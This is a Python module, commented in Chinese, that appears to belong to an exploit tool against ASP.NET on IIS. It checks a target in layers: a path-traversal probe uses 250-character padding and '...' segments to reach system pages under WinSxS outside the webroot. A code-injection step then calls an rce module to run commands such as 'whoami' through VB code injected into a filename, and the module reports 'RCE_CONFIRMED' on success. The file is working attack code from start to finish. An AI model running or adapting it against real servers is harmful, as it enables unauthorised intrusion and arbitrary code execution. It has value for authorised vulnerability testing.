# -*- coding: utf-8 -*-
"""分层验证：把"能不能打"拆成三道可独立证伪的关卡。

L1 版本层  —— 目标 System.Web.dll 是否低于修复基线（决定"是否受影响"）
L2 穿越层  —— Gadget A：三点回溯能否让 ASP.NET 解析到 webroot 之外的真实文件
L3 执行层  —— Gadget C：VB 编译管道能否被文件名注入改写（决定"能否直接 RCE"）

三层各自有独立的判据，任何一层失败都不允许上层"假装成功"。
"""

import re
from urllib.parse import quote

from .payload import WINSXS_DIRS, build_request, send_raw, parse_response

PAD = "A" * 250          # 把 webroot+path 顶过 259，触发长路径弱检查
CN_ERROR_HINTS = ("分析器错误", "编译错误", "Parser Error", "Compilation Error")
HINTS_404 = ("文件", "不存在", "Could not find", "does not exist")


def _get(target, path, timeout=10.0):
    host, port, tls, raw = build_request(target, path)
    try:
        resp = parse_response(send_raw(host, port, tls, raw, timeout))
    except OSError as exc:
        return {"code": 0, "body": b"", "error": str(exc), "headers": []}
    return resp


def _text(resp):
    b = resp.get("body") or b""
    return b.decode("utf-8", "ignore")


def _classify(resp):
    """把一次响应归到：穿越成功 / 被长度拦 / 被配置拦 / 失败。"""
    code = resp.get("code") or 0
    body = _text(resp)
    if code == 0:
        return "unreachable", resp.get("error", "")
    if code == 200:
        return "ok", "直接回显"
    if code == 400:
        return "url_too_long", "被 maxUrlLength 拦截"
    if code in (404, 500) and any(h in body for h in CN_ERROR_HINTS):
        # 走到编译/解析管道 = 物理路径已经被解析到 webroot 之外
        return "traversed", "进入编译管道（%d）" % code
    if code in (403, 401):
        return "blocked", "被授权或请求筛选拦截"
    return "failed", "HTTP %d" % code


def probe_traversal(target, timeout=10.0, limit=4):
    """L2：用 250 字符填充 + 三级三点回溯，打 C:\\Windows\\WinSxS 下的系统页。

    这个页面在默认安装里恒定存在，且不会被 IIS 直接提供 ——
    一旦响应变成"分析器错误/编译错误"，就说明 ASP.NET 已经拿到了
    webroot 之外的物理文件，Gadget A 成立。
    """
    attempts = []
    for name in WINSXS_DIRS[:limit]:
        path = ("/%s/.../.../.../Windows/WinSxS/%s/default.aspx" % (PAD, name))
        resp = _get(target, path, timeout)
        state, note = _classify(resp)
        attempts.append({
            "dir": name,
            "path_len": len(path) + 18,
            "code": resp.get("code") or 0,
            "state": state,
            "note": note,
        })
        if state == "traversed":
            return {"ok": True, "attempts": attempts,
                    "note": "三点回溯生效，ASP.NET 解析到 webroot 之外的真实文件"}
    ok = any(a["state"] == "url_too_long" for a in attempts)
    return {"ok": False, "attempts": attempts,
            "note": ("站点 maxUrlLength 太小，需冒号走私绕过" if ok
                     else "未观察到编译管道响应，穿越不成立")}


def probe_injection(target, timeout=10.0, page="probe.aspx", cmd="whoami"):
    """L3：把 VB 代码塞进文件名，看编译管道是否真的执行了它。

    判据是"命令回显"，不是"编译报错"。报错只说明代码被当成代码解析了，
    离执行还差一步；只有拿到 cmd 的真实输出才算打通。
    """
    from . import rce

    candidates = [page]
    for fallback in ("Default.aspx", "default.aspx", "index.aspx"):
        if fallback not in candidates:
            candidates.append(fallback)

    tried = []
    for name in candidates:
        ok, out, meta = rce.execute(target, cmd, page=name, timeout=timeout)
        tried.append({"page": name, "ok": ok, "detail": out,
                      "path": meta.get("path", ""), "code": meta.get("code")})
        if ok:
            return {
                "code": 200,
                "state": "executed",
                "compiler": "",
                "note": "注入代码被执行，%s 回显正常" % cmd,
                "page": name,
                "path": meta.get("path", ""),
                "output": out,
                "attempts": tried,
            }

    last = tried[-1]["detail"] if tried else "无可用宿主页"
    m = re.search(r"(BC\d{5})", last)
    if m:
        state, note = "rejected_by_compiler", "编译器拒绝注入语法：%s" % last
    elif "404" in last:
        state, note = "path_not_found", last
    elif "400" in last:
        state, note = "url_too_long", last
    else:
        state, note = "failed", last
    return {"code": 0, "state": state, "compiler": m.group(1) if m else "",
            "note": note, "page": candidates[0], "output": "", "attempts": tried}


def run(target, timeout=10.0, page="probe.aspx"):
    """跑完三层，返回带结论的结构。"""
    l2 = probe_traversal(target, timeout)
    l3 = probe_injection(target, timeout, page=page)
    if l3["state"] == "executed":
        verdict = "RCE_CONFIRMED"
        summary = "路径穿越与代码注入均已复现，可执行任意代码"
    elif l2["ok"]:
        verdict = "TRAVERSAL_ONLY"
        summary = "路径穿越已复现，代码注入层未复现"
    else:
        verdict = "NOT_REPRODUCED"
        summary = "未复现可利用行为"
    return {
        "target": target,
        "level2_traversal": l2,
        "level3_injection": l3,
        "verdict": verdict,
        "summary": summary,
    }
